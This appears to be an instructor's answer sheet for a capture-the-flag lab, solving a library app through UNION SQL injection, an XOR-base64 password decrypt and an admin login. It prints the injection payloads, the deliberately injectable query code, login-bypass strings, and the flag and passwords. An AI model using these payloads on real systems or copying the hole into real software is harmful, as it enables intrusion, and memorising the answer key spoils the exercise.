# BookNest — Solution  (KEEP AWAY FROM PLAYERS)

**Flag:** `SHM{d3crypt3d_4dm1n_l0g1n}`

The flag is **not stored in the database.** The intended path is three linked steps:

1. **SQL injection** (UNION, in the public search) to dump the `users` table.
2. **Crypto** — the admin password is stored with a *reversible* cipher; decrypt it.
3. **Real login** as admin with the recovered password → the dashboard prints the flag.

There is no login bypass — the login is parameterised on purpose, and the dashboard
cookie is signed, so the only way in is to actually recover the admin password.

---

## Step 1 — UNION SQL injection in search  (`GET /search`)

`server.js`:
```js
const sql =
  `SELECT title, author, year FROM books WHERE title LIKE '%${q}%' ORDER BY year DESC`;
```
Raw string concatenation, string context, 3 selected columns. Verbose DB errors are
rendered on the page as hints.

1. **Break it:** `/search?q='` → SQL syntax error (confirms injectable, string context).
2. **Count columns:** `/search?q=x' ORDER BY 3-- -` ok, `ORDER BY 4-- -` →
   `Unknown column '4' in 'order clause'` → **3 columns**.
3. **Confirm reflection:** `/search?q=zzz%' UNION SELECT 1,2,3-- -` → Title=1, Author=2, Year=3.
4. **Dump the staff table:**
   ```
   /search?q=zzz%' UNION SELECT group_concat(username,0x3a,password,0x3a,role SEPARATOR 0x0a),2,3 FROM users-- -
   ```
   Returns, in the Title cell:
   ```
   admin:P1kPAVwfCiNeCjdfQ1pb:admin
   rhea:Fw0eGEUJBhwUXl9a:librarian
   mani:PB4IAQwYFksvHAcGAFFU:librarian
   ```
   The `password` values are **not** plaintext and **not** a one-way hash — they're a
   reversible cipher (see step 2). We want the **admin** row.

   URL-encoded one-liner:
   ```
   /search?q=zzz%25%27%20UNION%20SELECT%20group_concat(username,0x3a,password,0x3a,role%20SEPARATOR%200x0a),2,3%20FROM%20users--%20-
   ```

---

## Step 2 — Decrypt the admin password  (reversible cipher)

The stored blob is **`base64( XOR(plaintext, key="shm") )`**.
Admin blob: `P1kPAVwfCiNeCjdfQ1pb`  →  plaintext **`L1br4ryK3y_2026`**.

**CyberChef recipe:**  `From Base64`  →  `XOR` with key `shm` (UTF8).

**Command line:**
```bash
# python
python3 - <<'PY'
import base64, itertools
b = base64.b64decode("P1kPAVwfCiNeCjdfQ1pb")
k = b"shm"
print(bytes(c ^ k[i % 3] for i, c in enumerate(b)).decode())   # L1br4ryK3y_2026
PY
```
```bash
# node
node -e 'const b=Buffer.from("P1kPAVwfCiNeCjdfQ1pb","base64"),k=Buffer.from("shm");console.log(Buffer.from(b.map((c,i)=>c^k[i%3])).toString())'
```

*How a player knows it's XOR+base64:* the value is valid Base64 but decodes to
non-printable bytes (not a readable string, not a hash length) → a layered cipher.
Base64→XOR with a short key is the classic next guess; `shm`/`SHM` is a natural key
to try for this workshop. (Make the key a graded hint if needed.)

---

## Step 3 — Log in for real → flag

Go to `/login`, sign in as:
- **Username:** `admin`
- **Password:** `L1br4ryK3y_2026`

The app re-encrypts the submitted password and matches it against the stored blob, so
only the correct plaintext authenticates. You land on `/members`, which detects your
admin role and prints:

> 🎉 **Admin access granted** — `SHM{d3crypt3d_4dm1n_l0g1n}`

(Logging in as `rhea` / `mani` works too if those blobs are decrypted, but they are
`librarian` role and the dashboard shows the flag to **admin** only.)

---

## Why the shortcuts are closed
- **No `flags` table** — the flag isn't in the DB, so UNION can't read it directly.
  (`import.sql` drops any leftover `flags` table from the earlier build.)
- **Login is parameterised** — `WHERE username = ? AND password = ?`. Classic
  bypasses (`admin'-- `, `' OR '1'='1'-- `) return 401.
- **Signed session cookies** — forging `staff=admin; role=admin` fails the HMAC and
  redirects to `/login`; the flag is never shown without a genuine login.
- **Passwords are reversible, not bcrypt** — on purpose; the puzzle is the decrypt.
- **No stacked queries** (`multipleStatements` off); output is HTML-escaped (no XSS).

## Reset / verify locally (XAMPP MySQL on 3307)
```bash
/c/xampp/mysql/bin/mysql.exe -u root --port=3307 booknest < db/import.sql
DB_PORT=3307 npm start      # then walk steps 1–3 against http://localhost:3000
```

## Key values (instructor reference)
| Item | Value |
|------|-------|
| Flag | `SHM{d3crypt3d_4dm1n_l0g1n}` |
| Cipher | `base64( XOR(pw, "shm") )` |
| admin blob → pw | `P1kPAVwfCiNeCjdfQ1pb` → `L1br4ryK3y_2026` |
| rhea  blob → pw | `Fw0eGEUJBhwUXl9a` → `desk-duty-77` |
| mani  blob → pw | `PB4IAQwYFksvHAcGAFFU` → `Overdue#Books99` |
